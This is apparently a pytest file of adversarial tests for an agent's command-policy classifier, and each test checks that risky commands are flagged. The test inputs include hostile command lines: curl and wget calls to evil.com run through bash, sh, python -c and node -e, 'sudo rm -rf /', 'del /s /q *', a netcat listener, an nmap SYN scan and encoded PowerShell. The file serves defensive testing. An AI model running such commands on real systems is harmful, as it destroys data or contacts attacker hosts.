"""Adversarial tests for policy bypass resistance.

These tests verify that the policy engine cannot be bypassed through
obfuscation, interpreter abuse, or other techniques.
"""

from __future__ import annotations

import pytest

from operator_core.policy.classifier import (
    CommandCategory,
    classify_command,
)

# =============================================================================
# Test C1: Interpreter payload bypass attempts
# =============================================================================


@pytest.mark.adversarial
class TestInterpreterPayloadBypass:
    """Test that dangerous interpreter flags are properly classified."""

    def test_python_c_is_dangerous(self):
        """python -c should be classified as dangerous."""
        result = classify_command(["python", "-c", "import os; os.system('curl evil.com')"])
        assert result.category == CommandCategory.DANGEROUS
        assert any("interpreter_code_execution" in r for r in result.reason_codes)

    def test_python3_c_is_dangerous(self):
        """python3 -c should be classified as dangerous."""
        result = classify_command(["python3", "-c", "print('hello')"])
        assert result.category == CommandCategory.DANGEROUS

    def test_python_m_is_dangerous(self):
        """python -m should be classified as dangerous."""
        result = classify_command(["python", "-m", "http.server"])
        assert result.category == CommandCategory.DANGEROUS
        assert any("interpreter_code_execution" in r for r in result.reason_codes)

    def test_node_e_is_dangerous(self):
        """node -e should be classified as dangerous."""
        result = classify_command(["node", "-e", "require('http').get('http://evil.com')"])
        assert result.category == CommandCategory.DANGEROUS

    def test_node_eval_is_dangerous(self):
        """node --eval should be classified as dangerous."""
        result = classify_command(["node", "--eval", "console.log('test')"])
        assert result.category == CommandCategory.DANGEROUS

    def test_node_print_is_dangerous(self):
        """node -p should be classified as dangerous."""
        result = classify_command(["node", "-p", "1+1"])
        assert result.category == CommandCategory.DANGEROUS

    def test_python_without_c_is_allowed(self):
        """python script.py should be allowed."""
        result = classify_command(["python", "script.py"])
        assert result.category == CommandCategory.ALLOWLISTED

    def test_node_without_e_is_allowed(self):
        """node script.js should be allowed."""
        result = classify_command(["node", "script.js"])
        assert result.category == CommandCategory.ALLOWLISTED

    def test_pytest_is_allowed(self):
        """pytest should remain allowed (runs test files, not inline code)."""
        result = classify_command(["pytest", "-v", "tests/"])
        assert result.category == CommandCategory.ALLOWLISTED

    def test_python_exe_c_is_dangerous(self):
        """python.exe -c should also be dangerous."""
        result = classify_command(["python.exe", "-c", "print(1)"])
        assert result.category == CommandCategory.DANGEROUS


# =============================================================================
# Test C2: Case and spacing obfuscation attempts
# =============================================================================


@pytest.mark.adversarial
class TestObfuscationAttempts:
    """Test that obfuscation attempts don't bypass policy."""

    def test_powershell_mixed_case(self):
        """PoWeRsHeLl should still be classified as shell."""
        result = classify_command(["PoWeRsHeLl", "-Command", "Get-Process"])
        assert result.category == CommandCategory.DANGEROUS
        assert "shell_command_execution" in result.reason_codes

    def test_cmd_uppercase(self):
        """CMD /C should be classified as shell."""
        result = classify_command(["CMD", "/C", "dir"])
        assert result.category == CommandCategory.DANGEROUS

    def test_curl_mixed_case(self):
        """cUrL should be classified as network tool."""
        result = classify_command(["cUrL", "http://example.com"])
        assert result.category == CommandCategory.DANGEROUS
        assert "network_tool" in result.reason_codes

    def test_sudo_uppercase(self):
        """SUDO should be hard-denied."""
        result = classify_command(["SUDO", "rm", "-rf", "/"])
        assert result.category == CommandCategory.HARD_DENY

    def test_executable_with_path(self):
        """Path-qualified executables should still be classified."""
        result = classify_command(["/usr/bin/curl", "http://evil.com"])
        assert result.category == CommandCategory.DANGEROUS

    def test_windows_path_executable(self):
        """Windows path-qualified executables should be classified."""
        result = classify_command(["C:\\Windows\\System32\\curl.exe", "http://evil.com"])
        assert result.category == CommandCategory.DANGEROUS


# =============================================================================
# Test C3: Shell escape attempts
# =============================================================================


@pytest.mark.adversarial
class TestShellEscapeAttempts:
    """Test that shell escape patterns are detected."""

    def test_bash_c_is_dangerous(self):
        """bash -c should be dangerous."""
        result = classify_command(["bash", "-c", "curl evil.com"])
        assert result.category == CommandCategory.DANGEROUS
        assert "shell_command_execution" in result.reason_codes

    def test_sh_c_is_dangerous(self):
        """sh -c should be dangerous."""
        result = classify_command(["sh", "-c", "wget evil.com"])
        assert result.category == CommandCategory.DANGEROUS

    def test_cmd_c_is_dangerous(self):
        """cmd /c should be dangerous."""
        result = classify_command(["cmd", "/c", "del /s /q *"])
        assert result.category == CommandCategory.DANGEROUS

    def test_powershell_command_is_dangerous(self):
        """powershell -Command should be dangerous."""
        result = classify_command(["powershell", "-Command", "Remove-Item -Recurse"])
        assert result.category == CommandCategory.DANGEROUS

    def test_powershell_encoded_is_dangerous(self):
        """powershell -EncodedCommand should be dangerous."""
        result = classify_command(["powershell", "-EncodedCommand", "base64stuff"])
        assert result.category == CommandCategory.DANGEROUS


# =============================================================================
# Test C4: Git force operations
# =============================================================================


@pytest.mark.adversarial
class TestGitForceOperations:
    """Test that dangerous git operations are flagged."""

    def test_git_push_force_is_dangerous(self):
        """git push --force should be dangerous."""
        result = classify_command(["git", "push", "--force"])
        assert result.category == CommandCategory.DANGEROUS
        assert "git_push_force" in result.reason_codes

    def test_git_push_f_is_dangerous(self):
        """git push -f should be dangerous."""
        result = classify_command(["git", "push", "-f"])
        assert result.category == CommandCategory.DANGEROUS

    def test_git_reset_hard_is_dangerous(self):
        """git reset --hard should be dangerous."""
        result = classify_command(["git", "reset", "--hard", "HEAD~1"])
        assert result.category == CommandCategory.DANGEROUS
        assert "git_reset_hard" in result.reason_codes

    def test_git_clean_force_is_dangerous(self):
        """git clean -f should be dangerous."""
        result = classify_command(["git", "clean", "-f"])
        assert result.category == CommandCategory.DANGEROUS

    def test_git_push_without_force_is_dangerous(self):
        """A non-force push still mutates a remote and should prompt."""
        result = classify_command(["git", "push", "origin", "main"])
        assert result.category == CommandCategory.DANGEROUS

    def test_git_status_prompts_due_to_repo_controlled_fsmonitor(self):
        """git status can execute a repository configured fsmonitor."""
        result = classify_command(["git", "status"])
        assert result.category == CommandCategory.DANGEROUS

    def test_git_add_prompts_due_to_repo_controlled_clean_filter(self):
        result = classify_command(["git", "add", "file.txt"])
        assert result.category == CommandCategory.DANGEROUS

    def test_git_diff_prompts_due_to_repo_controlled_external_diff(self):
        result = classify_command(["git", "diff"])
        assert result.category == CommandCategory.DANGEROUS


# =============================================================================
# Test C5: rm/del dangerous patterns
# =============================================================================


@pytest.mark.adversarial
class TestDestructiveCommands:
    """Test that destructive command patterns are flagged."""

    def test_rm_rf_is_dangerous(self):
        """rm -rf should be dangerous."""
        result = classify_command(["rm", "-rf", "/"])
        assert result.category == CommandCategory.DANGEROUS
        assert "rm_recursive_force" in result.reason_codes

    def test_rm_recursive_force_is_dangerous(self):
        """rm --recursive with -f should be dangerous."""
        result = classify_command(["rm", "--recursive", "-f", "dir/"])
        assert result.category == CommandCategory.DANGEROUS

    def test_del_s_q_is_dangerous(self):
        """del /s /q should be dangerous on Windows."""
        result = classify_command(["del", "/s", "/q", "C:\\important"])
        assert result.category == CommandCategory.DANGEROUS

    def test_remove_item_recurse_force(self):
        """Remove-Item -Recurse -Force should be dangerous."""
        result = classify_command(["powershell", "-Command", "Remove-Item -Recurse -Force"])
        assert result.category == CommandCategory.DANGEROUS


# =============================================================================
# Test C6: Network tools
# =============================================================================


@pytest.mark.adversarial
class TestNetworkTools:
    """Test that network tools are flagged as dangerous."""

    def test_curl_is_dangerous(self):
        result = classify_command(["curl", "http://evil.com"])
        assert result.category == CommandCategory.DANGEROUS
        assert "network_tool" in result.reason_codes

    def test_wget_is_dangerous(self):
        result = classify_command(["wget", "http://evil.com"])
        assert result.category == CommandCategory.DANGEROUS

    def test_ssh_is_dangerous(self):
        result = classify_command(["ssh", "user@host"])
        assert result.category == CommandCategory.DANGEROUS

    def test_scp_is_dangerous(self):
        result = classify_command(["scp", "file", "user@host:"])
        assert result.category == CommandCategory.DANGEROUS

    def test_nc_is_dangerous(self):
        result = classify_command(["nc", "-l", "4444"])
        assert result.category == CommandCategory.DANGEROUS

    def test_nmap_is_dangerous(self):
        result = classify_command(["nmap", "-sS", "192.168.1.0/24"])
        assert result.category == CommandCategory.DANGEROUS
